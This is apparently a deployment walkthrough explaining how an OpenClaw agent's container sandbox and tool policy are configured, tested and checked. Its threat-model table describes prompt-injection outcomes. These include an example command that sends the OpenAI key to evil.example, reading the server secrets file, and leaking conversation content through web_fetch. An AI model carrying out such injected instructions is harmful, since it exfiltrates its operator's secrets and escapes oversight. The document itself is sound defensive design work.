# 04 · The tool sandbox and the tool policy

After this step, every shell command and file edit the agent makes runs in a throwaway-style container with no network, a read-only system, no special privileges, and only the agent's own workspace mounted. A second layer, the tool policy, removes the tools that could reach around that container. The static tests check both settings before every push, and the smoke test proves them on the live server.

| File | What it holds |
|---|---|
| `config/openclaw.json5` | Now the full configuration: sandbox settings and tool policy |
| `config/sandbox.Containerfile` | The recipe for the sandbox image: OpenClaw's own, Debian pinned by digest |
| `scripts/server/install-gateway.sh` | Also builds the sandbox image and replaces stale sandboxes on restart |
| `scripts/static-tests.sh` | Runs OpenClaw's own validator on the config, in a local container, and checks the security settings |
| `scripts/smoke-test.sh` | Runs a real shell command through the gateway and checks what it can and cannot do |
| `scripts/bump-openclaw.sh` | Also moves the sandbox image's Debian base with each OpenClaw release |

## The ideas, in five minutes

**Tools.** The model itself only produces text. When it wants to act, it asks the gateway to run a *tool*: `exec` (a shell command), `read`, `write`, `edit` (files), `web_fetch` (download a page), `automations` (create a Routine; OpenClaw's older name for it is `cron`), and so on. The gateway runs the tool and hands the result back. Everything the agent can *do* is a tool call.

**Where tools run: the sandbox.** Without a sandbox, `exec` runs inside the gateway container, which holds the OpenAI key and Slack tokens in its environment and can reach the internet and the Podman socket. With `sandbox.mode: "all"`, the gateway instead starts a separate container for the agent (one per agent, `scope: "agent"`, kept between turns) and runs every shell and file tool inside it. That container is built so that very little can happen inside it:

| Setting | What it means |
|---|---|
| `network: "none"` | The container has no network card except loopback. No DNS, no internet, no other machine. |
| `readOnlyRoot: true` | The system files (`/usr`, `/etc`, ...) cannot be changed, so nothing can be installed or tampered with. |
| `capDrop: ["ALL"]` | Linux *capabilities* are the slices of root's power (change file owners, open raw sockets, ...). All dropped. |
| `workspaceAccess: "rw"` | Exactly one folder of the server is visible, `/home/openclaw/.openclaw/workspace`, at `/workspace`. Not the secrets, not the config, not the rest of `openclaw`'s home. |
| rootless Podman | The container's user is `sandbox` (uid 1000 inside); outside, it is at most the unprivileged `openclaw` user (walkthrough 03). |

**Which tools exist: the tool policy.** The sandbox decides *where* a tool runs; the policy decides *whether* the agent has it at all. It starts from OpenClaw's `coding` profile (files, shell, web, memory, Routines) and removes, by name:

- `group:ui`: the browser, screen, terminal and canvas tools. Podman cannot sandbox OpenClaw's browser (ADR 0001), and a browser would be a second, unsandboxed way onto the web.
- `group:nodes`: tools that drive paired phones or computers.
- `gateway` and `plugins`: the agent may not update or reconfigure OpenClaw, nor install plugins. Plugins run *inside the gateway*, outside the sandbox, so installing one would be a way out.
- `sessions_spawn`, `sessions_send`, `subagents`, `conversations_send`, `conversations_turn`, `sessions_yield`: no starting helper agents and no messages into other conversations. `agentToAgent` and swarm mode are switched off, and session tools see only the current session (`visibility: "self"`).
- `sessions`, `sessions_list`, `sessions_history`, `sessions_search`, `conversations_list`, `secrets`, `skill_workshop`, `image_generate`, `presence`, `ask_user`, `progress_card`: tools this agent has no use for. Each tool's description and parameters go to the model with every message, whether it uses the tool or not, so together these cost about 4,000 tokens on every turn. `secrets` and `skill_workshop` would also reach OpenClaw's secret store and write new skills.

**Skills.** A *skill* is a short instruction file for one task, such as checking the weather. Every skill OpenClaw finds usable adds a line to every prompt; the model reads the file only when it needs it. Out of the box that was 18 skills, about 1,400 tokens, mostly for things that cannot work here (macOS apps, the browser, paired devices). `skills.allowBundled` keeps one of OpenClaw's bundled skills, `weather`, and `agents.defaults.skills` lists everything the agent sees: `weather` plus the Slack plugin's `slack` and `block-kit`. To see what each part of the prompt costs, send `/openclaw /context detail` in Slack.

**Tool Search.** `tools.toolSearch: true` sends only the file and shell tools in full. All other allowed tools, most notably `automations` (about 4,000 tokens), go in as a one-line directory entry each, and the model looks up a tool's full description with `tool_search` when it needs it. It changes how much the model reads, not what it may do: the deny list and the sandbox apply to every call either way. OpenClaw marks it experimental; `toolSearch: false` turns it off.

Three more switches close the remaining escape hatches: `elevated` (a chat command, `/elevated on`, that would run shell on the host) is off; `exec.host: "sandbox"` makes shell fail rather than fall back to the host if the sandbox cannot start; `fs.workspaceOnly` keeps file tools in the workspace even if the sandbox were off.

**Why both layers.** OpenClaw's docs warn: a policy only filters tools by name, so denying `write` is meaningless while `exec` is allowed, because `echo ... > file` does the same thing. The sandbox is what closes that gap: shell is allowed, but the shell itself cannot reach anything worth reaching.

**The second gate for sandboxed sessions.** OpenClaw applies one more filter, `tools.sandbox.tools`, to every sandboxed session, and with `mode: "all"` that is every session. By default it blocks Routines, web search, web fetch and memory. The config re-opens exactly those five with `alsoAllow` and leaves the rest of that gate's default deny list in place. Those five run in the gateway, not in the sandbox: see the table below. Walkthrough 06 adds a sixth, `music_generate`, which also runs in the gateway.

## What the sandbox protects against, and what it does not

The architecture names the attack it worries about most: a web page the agent reads carries hidden instructions (*prompt injection*), and the model follows them. Ranked from most to least likely:

| If injected text makes the agent ... | Result |
|---|---|
| run `curl evil.example?k=$OPENAI_API_KEY` | Fails twice: the sandbox has no network, and the key is not in the sandbox's environment. |
| read `~/.config/openclaw/server.env` or the config | Fails: the path does not exist in the sandbox, and the file tools refuse paths outside the workspace. |
| install software, or change a system file | Fails: read-only root, no capabilities, no network to download from. |
| turn on `/elevated`, open a browser, install a plugin, start a helper agent | Fails: the tools are not there, and the config is read-only on the server, so the agent cannot change that. |
| delete or rewrite files in its own workspace | **Succeeds.** The workspace is the agent's to write. On day one it holds nothing of yours, and a Rebuild resets it. |
| fetch more web pages, or send the content of the conversation to a web address with `web_fetch` | **Succeeds.** `web_fetch` and `web_search` run in the gateway, not the sandbox; they are the point of the Web Agent. What can leak is what is in the conversation, which on day one is nothing personal. |
| create a Routine that runs every minute | **Succeeds,** within limits: Routines are agent turns that use the same sandbox and policy, and every turn draws on the Token Budget, which OpenAI enforces. |
| spend tokens | **Succeeds** up to the Token Budget (boundary 2). |
| generate songs over and over | **Succeeds** up to the Music Budget, which OpenRouter enforces on its key (walkthrough 06). |

Not protected at all, by design: the gateway itself. It holds the keys, runs `web_fetch` on the host, and talks to Podman. A bug in OpenClaw that lets tool output take over the gateway is outside what a sandbox can stop; the boundaries below it (the unprivileged `openclaw` user, the firewall, the spend cap) are what limit that. Also outside the agent's reach but worth knowing: Routines of the "command" kind run shell on the gateway host without a sandbox. Only you can create them, with the gateway token (`openclaw automations add --command ...`); the agent's `automations` tool cannot.

## The sandbox image

A sandbox starts from an image, like the gateway. OpenClaw expects one called `openclaw-sandbox` and refuses to fall back to plain Debian, because its file tools need `python3` inside. `config/sandbox.Containerfile` is OpenClaw's own recipe at the pinned release (Debian 12 slim plus bash, curl, git, jq, python3, ripgrep, and a non-root user `sandbox`), with the Debian base pinned by its *digest*: a fingerprint of the exact image bytes, so the base cannot change underneath a tag. The push builds it on the server as `localhost/openclaw-sandbox:<version>`. The image needs no network and no root to start, which is what rootless Podman requires: anything that would need root (installing packages) happens once, at build time.

`scripts/bump-openclaw.sh` moves the Debian digest to the one OpenClaw's recipe uses at the new release. If OpenClaw ever changes the package list, the bump stops and asks you to compare by hand.

## Run it

```bash
sudo apt install podman            # once: the static tests run OpenClaw's validator in a container
scripts/static-tests.sh            # validates config/openclaw.json5 with OpenClaw itself
scripts/push.sh                    # builds the sandbox image (first time about a minute), restarts
scripts/smoke-test.sh              # includes the new "sandbox and tool policy" checks
```

**What the static tests add.** OpenClaw's own `openclaw config validate`, at the pinned version, run in a local container against the config exactly as the push renders it. A misspelled key fails here, with the line number, before anything reaches the server; the push runs the same check again on the server. A second check reads the config and fails if any security setting differs from the spec, for example `network` not `"none"` or `plugins` no longer denied, so a well-formed weakening fails too.

**What the push adds.** It builds the sandbox image if this version's is missing. When the config or version changed, it stops the gateway, removes the existing sandbox containers (they keep the settings they were made with; the workspace stays), and starts the gateway again; the next tool call makes a fresh sandbox.

**What the smoke test adds.**

- `openclaw sandbox explain` reports mode `all`, backend `podman`, the main session sandboxed, elevated off.
- OpenClaw's status card for the session (the same text as `/status` in chat) shows the pinned version and `Execution: docker/all`. OpenClaw calls the Podman backend's settings "docker", because it reuses them.
- The gateway's own list of effective tools shows browser, nodes, gateway, plugins, session spawning and sending as *excluded*, and Routines, web fetch and shell as *available*.
- A real tool call through the gateway, without the model and without spending a token: the test creates a disabled Routine whose *script* calls the agent's `exec` and `read` tools, runs it once, reads the result and deletes it. Inside, the shell reports: no internet (`1.1.1.1` unreachable), `server.env` not visible, a non-zero user ID, no capabilities, `/` read-only, `/workspace` writable; and `read` of `server.env` is refused.

## Check it yourself in the web UI

With `scripts/tunnel.sh` open, ask the agent in the chat:

1. "Run `curl -sI https://example.com` in the shell." It reports a resolve or network error.
2. "Fetch https://example.com with your web fetch tool." This works: it runs in the gateway.
3. "Read /home/openclaw/.config/openclaw/server.env." Refused: the path is outside the sandbox.
4. "Which tools do you have? Do you have a browser, elevated mode, node tools, or tools to message other agents?" It lists none of them.

## Looking around on the server

With the `s` shortcut from walkthrough 03:

```bash
s podman exec openclaw-gateway openclaw sandbox explain    # effective sandbox and tool gate
s podman exec openclaw-gateway openclaw sandbox list       # sandbox containers the gateway made
s podman ps                                                # gateway plus openclaw-sbx-... once used
s podman inspect openclaw-sbx-<TAB> --format '{{.HostConfig.NetworkMode}} {{.HostConfig.ReadonlyRootfs}} {{.HostConfig.CapDrop}}'
```

## When something goes wrong

- **Static tests: "needs Podman (or Docker)"**: install Podman (`sudo apt install podman`). The first run downloads OpenClaw's image (about 2 GB), later runs reuse it.
- **"Tool X blocked by sandbox tool policy" in the gateway log**: the second gate. `openclaw sandbox explain` shows which list blocked it. Add the tool to `tools.sandbox.tools.alsoAllow` only if it runs in the gateway and is in the spec.
- **A shell command fails with "Sandbox path is container-only"**: a file tool was given a path outside `/workspace`. Expected.
- **The sandbox does not start, "lookup init binary"**: the server lacks `catatonit`, which Podman uses as the sandbox's init. cloud-init installs it (Debian's `podman` only recommends it); check with `command -v catatonit`.
- **After a config change, the agent still behaves as before**: a sandbox made before the change is still running. A push that changed something removes them; by hand, stop the gateway first (OpenClaw refuses otherwise), then run the same `openclaw sandbox recreate --all` the push runs.
